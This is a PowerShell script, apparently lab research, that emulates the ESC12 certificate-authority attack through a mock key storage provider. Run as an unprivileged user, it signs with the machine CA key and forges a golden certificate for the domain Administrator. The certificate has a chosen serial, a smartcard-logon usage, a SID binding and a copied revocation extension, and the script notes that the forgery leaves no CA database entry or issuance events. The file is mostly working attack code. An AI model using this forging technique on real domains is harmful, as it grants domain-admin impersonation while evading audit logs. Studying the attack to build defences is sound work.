# Invoke-Esc12Demo.ps1
#
# The low-privileged half of ESC12, emulated with MockKSP. Run as alice on
# CA01, from a normal (non-elevated) PowerShell. No administrator rights are
# used anywhere in this script.
#
# Steps:
#   0. negative control: opening the CA machine key through the real software
#      KSP must fail with NTE_PERM; the same open through MockKSP must succeed
#   1. import the public CA certificate into the user store
#   2. bind it to the machine CA key through MockKSP (the -repairstore step)
#      and prove the key signs by signing a challenge
#   3. forge a certificate for Administrator with a chosen serial, signed by
#      the CA key through that key handle
#   4. verify the chain and show that the serial is absent from the CA database
#
# Why this is not the source post's certutil one-liner: on Server 2022
# `certutil -csp <name>` only accepts legacy CryptoAPI CSP names. It fails with
# NTE_BAD_PROVIDER even for "Microsoft Software Key Storage Provider", so the
# -repairstore command from the ESC12 post cannot be used verbatim. This script
# performs the equivalent CNG operation: CERT_KEY_PROV_INFO with the KSP name,
# set with CertSetCertificateContextProperty (what certutil -repairstore does
# internally for a CSP).
#
# Lab only. Do not run this outside lab.local.

[CmdletBinding()]
param(
    [string]$CaCert = 'C:\lab\LAB-CA01-CA.cer',
    [string]$CaName = 'LAB-CA01-CA',
    [string]$KeyName = 'LAB-CA01-CA',
    [string]$TargetUser = 'Administrator',
    [string]$TargetUpn = 'administrator@lab.local',
    [string]$TargetDns = 'CA01.lab.local',
    [string]$Serial = '1122334455667788',
    [string]$Provider = 'MockKSP',
    [string]$TemplateCert = '',
    [string]$OutDir = (Join-Path $env:USERPROFILE 'esc12-demo'),
    [int]$ValidityYears = 5
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

function Get-NativeExit {
    if ($null -eq $LASTEXITCODE) { return 0 }
    return $LASTEXITCODE
}

function Step($n, $text) {
    Write-Host ''
    Write-Host ("[{0}] {1}" -f $n, $text)
}

# ---------------------------------------------------------------------------
# CNG helpers: open/sign through a named KSP, and bind a certificate to a key
# ---------------------------------------------------------------------------
if (-not ('MockKspNative' -as [type])) {
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;

public static class MockKspNative
{
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct CRYPT_KEY_PROV_INFO
    {
        public string pwszContainerName;
        public string pwszProvName;
        public uint dwProvType;
        public uint dwFlags;
        public uint cProvParam;
        public IntPtr rgProvParam;
        public uint dwKeySpec;
    }

    [DllImport("ncrypt.dll", CharSet = CharSet.Unicode)]
    private static extern int NCryptOpenStorageProvider(out IntPtr phProvider, string pszProviderName, uint dwFlags);
    [DllImport("ncrypt.dll", CharSet = CharSet.Unicode)]
    private static extern int NCryptOpenKey(IntPtr hProvider, out IntPtr phKey, string pszKeyName, uint dwLegacyKeySpec, uint dwFlags);
    [DllImport("ncrypt.dll")]
    private static extern int NCryptSignHash(IntPtr hKey, ref BCRYPT_PKCS1_PADDING_INFO pPaddingInfo, byte[] pbHashValue, int cbHashValue, byte[] pbSignature, int cbSignature, out int pcbResult, uint dwFlags);
    [DllImport("ncrypt.dll")]
    private static extern int NCryptFreeObject(IntPtr hObject);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    private struct BCRYPT_PKCS1_PADDING_INFO
    {
        [MarshalAs(UnmanagedType.LPWStr)]
        public string pszAlgId;
    }

    private const uint NCRYPT_MACHINE_KEY_FLAG = 0x20;
    private const uint NCRYPT_PAD_PKCS1_FLAG = 0x00000004;
    private const uint NTE_PERM = 0x80090010;

    // Returns the NCrypt status of opening the key in the given provider.
    public static uint OpenKeyStatus(string provider, string keyName, bool machine)
    {
        IntPtr prov = IntPtr.Zero, key = IntPtr.Zero;
        int st = NCryptOpenStorageProvider(out prov, provider, 0);
        if (st != 0) return unchecked((uint)st);
        try
        {
            st = NCryptOpenKey(prov, out key, keyName, 0, machine ? NCRYPT_MACHINE_KEY_FLAG : 0);
            return unchecked((uint)st);
        }
        finally
        {
            if (key != IntPtr.Zero) NCryptFreeObject(key);
            if (prov != IntPtr.Zero) NCryptFreeObject(prov);
        }
    }

    // PKCS#1 v1.5 SHA-256 signature with the named machine key in the provider.
    public static byte[] SignSha256(string provider, string keyName, byte[] digest)
    {
        IntPtr prov = IntPtr.Zero, key = IntPtr.Zero;
        int st = NCryptOpenStorageProvider(out prov, provider, 0);
        if (st != 0) throw new Exception(String.Format("NCryptOpenStorageProvider({0}) 0x{1:X8}", provider, (uint)st));
        try
        {
            st = NCryptOpenKey(prov, out key, keyName, 0, NCRYPT_MACHINE_KEY_FLAG);
            if (st != 0) throw new Exception(String.Format("NCryptOpenKey({0}) 0x{1:X8}", keyName, (uint)st));
            var pad = new BCRYPT_PKCS1_PADDING_INFO { pszAlgId = "SHA256" };
            byte[] sig = new byte[1024];
            int cb = 0;
            st = NCryptSignHash(key, ref pad, digest, digest.Length, sig, sig.Length, out cb, NCRYPT_PAD_PKCS1_FLAG);
            if (st != 0) throw new Exception(String.Format("NCryptSignHash 0x{0:X8}", (uint)st));
            Array.Resize(ref sig, cb);
            return sig;
        }
        finally
        {
            if (key != IntPtr.Zero) NCryptFreeObject(key);
            if (prov != IntPtr.Zero) NCryptFreeObject(prov);
        }
    }

    [DllImport("crypt32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr CertOpenStore(IntPtr lpszStoreProvider, uint dwEncodingType, IntPtr hCryptProv, uint dwFlags, string pvPara);
    [DllImport("crypt32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr CertFindCertificateInStore(IntPtr hCertStore, uint dwCertEncodingType, uint dwFindFlags, uint dwFindType, string pvFindPara, IntPtr pPrevCertContext);
    [DllImport("crypt32.dll", SetLastError = true)]
    private static extern bool CertSetCertificateContextProperty(IntPtr pCertContext, uint dwPropId, uint dwFlags, ref CRYPT_KEY_PROV_INFO pvData);
    [DllImport("crypt32.dll", SetLastError = true)]
    private static extern bool CertFreeCertificateContext(IntPtr pCertContext);
    [DllImport("crypt32.dll", SetLastError = true)]
    private static extern bool CertCloseStore(IntPtr hCertStore, uint dwFlags);

    private static readonly IntPtr CERT_STORE_PROV_SYSTEM_W = (IntPtr)10;
    private const uint CERT_SYSTEM_STORE_CURRENT_USER = 0x00010000;
    private const uint X509_ASN_ENCODING_PKCS7 = 0x00010001;
    private const uint CERT_FIND_SUBJECT_STR_W = 0x00080007;
    private const uint CERT_KEY_PROV_INFO_PROP_ID = 2;
    private const uint CRYPT_MACHINE_KEYSET = 0x00000020;

    // Binds a certificate in the current user's "My" store to keyName in the
    // named KSP. This is what certutil -repairstore does for a legacy CSP.
    public static void BindCertificate(string subject, string provider, string keyName)
    {
        IntPtr store = CertOpenStore(CERT_STORE_PROV_SYSTEM_W, 0, IntPtr.Zero, CERT_SYSTEM_STORE_CURRENT_USER, "My");
        if (store == IntPtr.Zero) throw new Exception("CertOpenStore failed " + Marshal.GetLastWin32Error());
        IntPtr cert = IntPtr.Zero;
        try
        {
            cert = CertFindCertificateInStore(store, X509_ASN_ENCODING_PKCS7, 0, CERT_FIND_SUBJECT_STR_W, subject, IntPtr.Zero);
            if (cert == IntPtr.Zero) throw new Exception("certificate '" + subject + "' not found in CurrentUser\\My (error " + Marshal.GetLastWin32Error() + ")");
            var kpi = new CRYPT_KEY_PROV_INFO
            {
                pwszContainerName = keyName,
                pwszProvName = provider,
                dwProvType = 0,
                dwFlags = CRYPT_MACHINE_KEYSET,
                cProvParam = 0,
                rgProvParam = IntPtr.Zero,
                dwKeySpec = 1
            };
            if (!CertSetCertificateContextProperty(cert, CERT_KEY_PROV_INFO_PROP_ID, 0, ref kpi))
                throw new Exception("CertSetCertificateContextProperty failed " + Marshal.GetLastWin32Error());
        }
        finally
        {
            if (cert != IntPtr.Zero) CertFreeCertificateContext(cert);
            CertCloseStore(store, 0);
        }
    }
}

// Signs the TBS certificate with the CA key held in the KSP, so the forgery
// needs nothing but the provider name and the key name.
public sealed class MockKspSignatureGenerator : X509SignatureGenerator
{
    private readonly string _provider;
    private readonly string _keyName;
    public MockKspSignatureGenerator(string provider, string keyName) { _provider = provider; _keyName = keyName; }

    public override byte[] GetSignatureAlgorithmIdentifier(HashAlgorithmName hashAlgorithm)
    {
        if (hashAlgorithm != HashAlgorithmName.SHA256) throw new NotSupportedException("SHA-256 only");
        // SEQUENCE { OID 1.2.840.113549.1.1.11, NULL }
        return new byte[] { 0x30, 0x0d, 0x06, 0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x01, 0x0b, 0x05, 0x00 };
    }

    // Only used if CertificateRequest asks for it; the forge path signs with
    // the bound certificate, so this is not exercised.
    protected override PublicKey BuildPublicKey() { throw new NotSupportedException("BuildPublicKey is not used by this demo"); }

    public override byte[] SignData(byte[] data, HashAlgorithmName hashAlgorithm)
    {
        if (hashAlgorithm != HashAlgorithmName.SHA256) throw new NotSupportedException("SHA-256 only");
        using (var sha = SHA256.Create())
        {
            return MockKspNative.SignSha256(_provider, _keyName, sha.ComputeHash(data));
        }
    }
}
'@
}

# ---------------------------------------------------------------------------
# Preconditions
# ---------------------------------------------------------------------------
$identity = [Security.Principal.WindowsIdentity]::GetCurrent()
$principal = [Security.Principal.WindowsPrincipal]::new($identity)
$isAdmin = $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

Write-Host "MockKSP ESC12 demo"
Write-Host ("user:   {0}" -f $identity.Name)
Write-Host ("sid:    {0}" -f $identity.User.Value)
Write-Host ("admin:  {0}" -f $isAdmin)
Write-Host ("host:   {0}" -f $env:COMPUTERNAME)
Write-Host ("provider: {0}  key: {1}" -f $Provider, $KeyName)

if ($isAdmin) {
    Write-Warning 'This session is elevated. ESC12 is about a non-admin shell; run it as alice for valid evidence.'
}
if ($env:COMPUTERNAME -ne 'CA01') {
    Write-Warning "Expected to run on CA01, current host is $env:COMPUTERNAME."
}

if (-not (Test-Path -LiteralPath $CaCert)) {
    $alt = Get-ChildItem -Path 'C:\ProgramData\MockKSP\state' -Filter 'CA-*.cer' -ErrorAction SilentlyContinue |
        Sort-Object LastWriteTime -Descending | Select-Object -First 1
    if ($alt) {
        $CaCert = $alt.FullName
        Write-Host "using backed-up CA certificate: $CaCert"
    } else {
        throw "CA certificate not found: $CaCert. Copy the public CA cert to that path first."
    }
}

New-Item -ItemType Directory -Force -Path $OutDir | Out-Null

# ---------------------------------------------------------------------------
# 0. Negative control: the real software KSP refuses a normal user
# ---------------------------------------------------------------------------
Step 0 "Negative control: open the CA machine key as $($identity.Name)"
$msStatus = [MockKspNative]::OpenKeyStatus('Microsoft Software Key Storage Provider', $KeyName, $true)
$mockStatus = [MockKspNative]::OpenKeyStatus($Provider, $KeyName, $true)
Write-Host ("Microsoft Software Key Storage Provider NCryptOpenKey = 0x{0:X8}" -f $msStatus)
Write-Host ("{0} NCryptOpenKey = 0x{1:X8}" -f $Provider, $mockStatus)
if ($msStatus -ne 0x80090010) {
    Write-Warning ("Expected NTE_PERM (0x80090010) from the software KSP; got 0x{0:X8}. Evidence is weaker than expected." -f $msStatus)
} else {
    Write-Host 'software KSP refused the caller: NTE_PERM, as in the ESC12 baseline'
}
if ($mockStatus -ne 0) {
    throw ("MockKSP did not open the CA key (0x{0:X8}). Check the provider registration and the broker." -f $mockStatus)
}
Write-Host 'MockKSP opened the same machine key with no caller check'

# ---------------------------------------------------------------------------
# 1. Import the CA certificate into the current user's store
# ---------------------------------------------------------------------------
Step 1 "Import the CA certificate into the user store"
& certutil.exe -addstore -user my $CaCert
if ((Get-NativeExit) -ne 0) { throw 'certutil -addstore failed.' }

$caFileCert = [System.Security.Cryptography.X509Certificates.X509Certificate2]::new($CaCert)
Write-Host ("CA subject: {0}" -f $caFileCert.Subject)
Write-Host ("CA serial:  {0}" -f $caFileCert.SerialNumber)
Write-Host ("CA SHA256:  {0}" -f $caFileCert.GetCertHashString([System.Security.Cryptography.HashAlgorithmName]::SHA256))

# ---------------------------------------------------------------------------
# 2. Bind the user-store certificate to the machine CA key via the KSP
# ---------------------------------------------------------------------------
Step 2 "Bind the certificate to the machine CA key via $Provider"
$caCn = ($caFileCert.Subject -split ',')[0] -replace '^CN=', ''
[MockKspNative]::BindCertificate($caCn, $Provider, $KeyName)
Write-Host "CERT_KEY_PROV_INFO set: container=$KeyName provider=$Provider machine=1"

$userCert = Get-ChildItem Cert:\CurrentUser\My |
    Where-Object { $_.Thumbprint -eq $caFileCert.Thumbprint } |
    Select-Object -First 1
if (-not $userCert) { throw 'The CA certificate is not present in Cert:\CurrentUser\My after the import.' }
Write-Host ("HasPrivateKey: {0}" -f $userCert.HasPrivateKey)
if (-not $userCert.HasPrivateKey) { throw 'The certificate still has no usable private key. The binding did not take.' }

# proof the bound key signs: sign a challenge, verify against the CA public key
$rsa = $null
try {
    $rsa = [System.Security.Cryptography.X509Certificates.RSACertificateExtensions]::GetRSAPrivateKey($userCert)
} catch {
    Write-Warning ("GetRSAPrivateKey could not wrap the proxied key: {0}" -f $_.Exception.Message)
}
$challenge = [System.Text.Encoding]::UTF8.GetBytes("esc12-mockksp-challenge-$([DateTime]::UtcNow.ToString('s'))")
if ($rsa) {
    $sig = $rsa.SignData($challenge, [System.Security.Cryptography.HashAlgorithmName]::SHA256, [System.Security.Cryptography.RSASignaturePadding]::Pkcs1)
    $sigOk = [System.Security.Cryptography.X509Certificates.RSACertificateExtensions]::GetRSAPublicKey($caFileCert).VerifyData($challenge, $sig, [System.Security.Cryptography.HashAlgorithmName]::SHA256, [System.Security.Cryptography.RSASignaturePadding]::Pkcs1)
    Write-Host ("challenge signature: {0} bytes, verified with CA public key: {1}" -f $sig.Length, $sigOk)
} else {
    $digest = [System.Security.Cryptography.SHA256]::Create().ComputeHash($challenge)
    $sig = [MockKspNative]::SignSha256($Provider, $KeyName, $digest)
    $sigOk = [System.Security.Cryptography.X509Certificates.RSACertificateExtensions]::GetRSAPublicKey($caFileCert).VerifyData($challenge, $sig, [System.Security.Cryptography.HashAlgorithmName]::SHA256, [System.Security.Cryptography.RSASignaturePadding]::Pkcs1)
    Write-Host ("challenge signature (KSP generator path): {0} bytes, verified with CA public key: {1}" -f $sig.Length, $sigOk)
}
if (-not $sigOk) { throw 'The challenge signature did not verify against the CA public key.' }

# ---------------------------------------------------------------------------
# 3. Forge a certificate for the target principal
# ---------------------------------------------------------------------------
Step 3 "Forge a certificate for $TargetUser"

$serialHex = ($Serial -replace '[^0-9A-Fa-f]', '')
if ($serialHex.Length -eq 0) { throw 'Serial must contain hex digits.' }
if (($serialHex.Length % 2) -ne 0) { throw 'Serial must have an even number of hex digits.' }
$serialBytes = [byte[]]::new([int]($serialHex.Length / 2))
for ($i = 0; $i -lt $serialBytes.Length; $i++) {
    $serialBytes[$i] = [Convert]::ToByte($serialHex.Substring($i * 2, 2), 16)
}
if ($serialBytes[0] -ge 0x80) { throw 'Serial must be positive: first byte below 0x80.' }

$gen = $null
try { $gen = [MockKspSignatureGenerator]::new($Provider, $KeyName) } catch { Write-Warning "generator unavailable: $_" }
# The forged leaf needs a key pair the attacker holds; the CA key only signs.
$leafKey = [System.Security.Cryptography.RSA]::Create(2048)
Write-Host ("leaf key: RSA {0} bits" -f $leafKey.KeySize)
$req = [System.Security.Cryptography.X509Certificates.CertificateRequest]::new(
    ("CN={0}" -f $TargetUser),
    $leafKey,
    [System.Security.Cryptography.HashAlgorithmName]::SHA256,
    [System.Security.Cryptography.RSASignaturePadding]::Pkcs1)

$san = [System.Security.Cryptography.X509Certificates.SubjectAlternativeNameBuilder]::new()
$san.AddDnsName($TargetDns)
$san.AddUserPrincipalName($TargetUpn)
$req.CertificateExtensions.Add($san.Build())

$ekuOids = [System.Security.Cryptography.OidCollection]::new()
$null = $ekuOids.Add(([System.Security.Cryptography.Oid]::new('1.3.6.1.5.5.7.3.2')))          # clientAuth
$null = $ekuOids.Add(([System.Security.Cryptography.Oid]::new('1.3.6.1.4.1.311.20.2.2')))  # smartcard logon
$req.CertificateExtensions.Add(([System.Security.Cryptography.X509Certificates.X509EnhancedKeyUsageExtension]::new($ekuOids, $false)))

$req.CertificateExtensions.Add(([System.Security.Cryptography.X509Certificates.X509KeyUsageExtension]::new(
    [System.Security.Cryptography.X509Certificates.X509KeyUsageFlags]::DigitalSignature, $true)))
$req.CertificateExtensions.Add(([System.Security.Cryptography.X509Certificates.X509BasicConstraintsExtension]::new(
    $false, $false, 0, $true)))

# Copy the CA-issued template certificate's CDP and AIA extensions when a
# template certificate is supplied. Measured on DC01 20348.587 (block 7, see
# results/golden-certificate-lab.md, lab notes not published, "The CDP: presence,
# not resolvability"):
# the KDC refuses a leaf with NO CDP extension (KDC_ERROR_CLIENT_NOT_TRUSTED,
# event 21 "unable to check revocation"), but a CDP that is present is enough,
# even one with no CRL behind it. Copying the real CA's CDP is therefore not
# required for PKINIT; it keeps the forged leaf looking like an issued one.
if ($TemplateCert -and (Test-Path -LiteralPath $TemplateCert)) {
    $tpl = [System.Security.Cryptography.X509Certificates.X509Certificate2]::new($TemplateCert)
    foreach ($oid in @('2.5.29.31', '1.3.6.1.5.5.7.1.1')) {
        $ext = $tpl.Extensions | Where-Object { $_.Oid.Value -eq $oid } | Select-Object -First 1
        if ($ext) {
            $req.CertificateExtensions.Add(([System.Security.Cryptography.X509Certificates.X509Extension]::new($ext.Oid, $ext.RawData, $false)))
            Write-Host ("copied extension {0} from {1}" -f $oid, (Split-Path -Leaf $TemplateCert))
        }
    }
} elseif ($TemplateCert) {
    Write-Warning "template certificate not found: $TemplateCert (forging without a CDP)"
}

# Strong certificate binding: 1.3.6.1.4.1.311.25.2 (szOID_NTDS_CA_SECURITY_EXT).
# The real CA format, measured on 20348.707 (Request 34, evidence
# 02-config/2C/patched-0707/item40-sid-extension-format.txt), is
#   SEQUENCE { [0] { OID 1.3.6.1.4.1.311.25.2.1, [0] { OCTET STRING(ASCII SID string) } } }
# The previous code wrote a bare OCTET STRING over the binary SID, which is not
# the CA format. Fixed 03/12/2026; the byte builder below is unit-checked against
# the real certificate, not yet re-run end to end.
# Resolve in the domain, not the local SAM: a bare 'Administrator' on CA01
# translates to CA01\Administrator (the machine SID), which is the wrong SID.
$account = [System.Security.Principal.NTAccount]::new("LAB\$TargetUser")
$sid = $account.Translate([System.Security.Principal.SecurityIdentifier])
$sidAscii = [System.Text.Encoding]::ASCII.GetBytes($sid.Value)
function Get-DerLength([int]$n) {
    if ($n -lt 0x80) { return [byte[]]@([byte]$n) }
    if ($n -le 0xFF) { return [byte[]]@(0x81, [byte]$n) }
    return [byte[]]@(0x82, [byte](($n -shr 8) -band 0xFF), [byte]($n -band 0xFF))
}
function New-DerTlv([byte]$tag, [byte[]]$content) {
    return [byte[]]@($tag) + (Get-DerLength $content.Length) + $content
}
$oidSid = [byte[]]@(0x06, 0x0A, 0x2B, 0x06, 0x01, 0x04, 0x01, 0x82, 0x37, 0x19, 0x02, 0x01)
$sidString = New-DerTlv 0x04 $sidAscii
$sidValue = New-DerTlv 0xA0 $sidString
$sidSeq = New-DerTlv 0x30 ((New-DerTlv 0xA0 ($oidSid + $sidValue)))
$req.CertificateExtensions.Add(([System.Security.Cryptography.X509Certificates.X509Extension]::new(
    '1.3.6.1.4.1.311.25.2', $sidSeq, $false)))
Write-Host ("SID: {0}" -f $sid.Value)

$notBefore = [DateTimeOffset]::UtcNow.AddDays(-1)
$notAfter = [DateTimeOffset]::UtcNow.AddYears($ValidityYears)
# Preferred path: sign with the certificate that is bound to the CA key. .NET
# resolves CERT_KEY_PROV_INFO with a CNG KSP name and signs through MockKSP.
$forged = $null
if ($rsa) {
    try {
        $forged = $req.Create($userCert, $notBefore, $notAfter, $serialBytes)
        Write-Host 'forged through the bound certificate key (CERT_KEY_PROV_INFO -> MockKSP)'
    } catch {
        Write-Warning ("bound-certificate signing failed: {0}" -f $_.Exception.Message)
    }
}
if (-not $forged) {
    if (-not $gen) { throw 'No signing path available: neither the bound certificate nor the generator signed.' }
    $forged = $req.Create($caFileCert, $gen, $notBefore, $notAfter, $serialBytes)
    Write-Host 'forged through the signature generator (CA key in MockKSP)'
}

$forged = [System.Security.Cryptography.X509Certificates.RSACertificateExtensions]::CopyWithPrivateKey($forged, $leafKey)
$pfxPath = Join-Path $OutDir ("forged-{0}-{1}.pfx" -f $TargetUser, $serialHex)
[IO.File]::WriteAllBytes($pfxPath, $forged.Export([System.Security.Cryptography.X509Certificates.X509ContentType]::Pfx, 'P@ssw0rd'))
Write-Host ("pfx (password P@ssw0rd): {0}" -f $pfxPath)

$cerPath = Join-Path $OutDir ("forged-{0}-{1}.cer" -f $TargetUser, $serialHex)
[IO.File]::WriteAllBytes($cerPath, $forged.RawData)
$b64Path = Join-Path $OutDir ("forged-{0}-{1}.b64" -f $TargetUser, $serialHex)
[IO.File]::WriteAllText($b64Path, [Convert]::ToBase64String($forged.RawData))

Write-Host ("subject:    {0}" -f $forged.Subject)
Write-Host ("issuer:     {0}" -f $forged.Issuer)
Write-Host ("serial:     {0}" -f $forged.SerialNumber)
Write-Host ("notAfter:   {0}" -f $forged.NotAfter.ToString('dd/MM/yyyy HH:mm:ss'))
Write-Host ("thumbprint: {0}" -f $forged.Thumbprint)
Write-Host ("written:    {0}" -f $cerPath)

# ---------------------------------------------------------------------------
# 4. Verify the chain against the CA and check the CA database
# ---------------------------------------------------------------------------
Step 4 'Verify the forged certificate chains to the CA'
# .NET Framework's X509Chain has no TrustMode; pass the CA as an extra store
# and allow the unknown authority, which still verifies the chain shape and
# the CA signature over the leaf.
$chain = [System.Security.Cryptography.X509Certificates.X509Chain]::new()
$chain.ChainPolicy.ExtraStore.Add($caFileCert)
$chain.ChainPolicy.VerificationFlags = [System.Security.Cryptography.X509Certificates.X509VerificationFlags]::AllowUnknownCertificateAuthority
$chain.ChainPolicy.RevocationMode = [System.Security.Cryptography.X509Certificates.X509RevocationMode]::NoCheck
$chainOk = $chain.Build($forged)
Write-Host ("chain valid: {0}" -f $chainOk)
foreach ($element in $chain.ChainElements) {
    Write-Host ("  {0}" -f $element.Certificate.Subject)
}
if (-not $chainOk) {
    foreach ($s in $chain.ChainStatus) {
        Write-Host ("  status: {0} - {1}" -f $s.Status, $s.StatusInformation.Trim())
    }
    throw 'The forged certificate does not chain to the CA.'
}

Step 5 'Check that the chosen serial is absent from the CA database'
& certutil.exe -view -restrict "SerialNumber=$serialHex" -out "SerialNumber,CommonName,RequestID,Disposition"
$viewExit = Get-NativeExit
if ($viewExit -ne 0) {
    Write-Warning 'certutil -view failed (likely lack of read rights on the CA database as a non-admin).'
    Write-Host ("Run as an administrator: certutil -view -restrict `"SerialNumber={0}`" -out `"SerialNumber,CommonName,RequestID,Disposition`"" -f $serialHex)
} else {
    Write-Host 'Expected: 0 rows. A row would mean the CA issued this certificate, which it did not.'
}

Write-Host ''
Write-Host 'Artifacts:'
Write-Host ("  {0}" -f $cerPath)
Write-Host ("  {0}" -f $b64Path)
Write-Host ''
Write-Host 'Next (outside this block): authenticate with the forged certificate over PKINIT and compare with'
Write-Host 'a certificate the CA issued normally. The forged one never appears in certsrv.msc and logs no 4886/4887.'
Write-Host 'EXIT_OK'
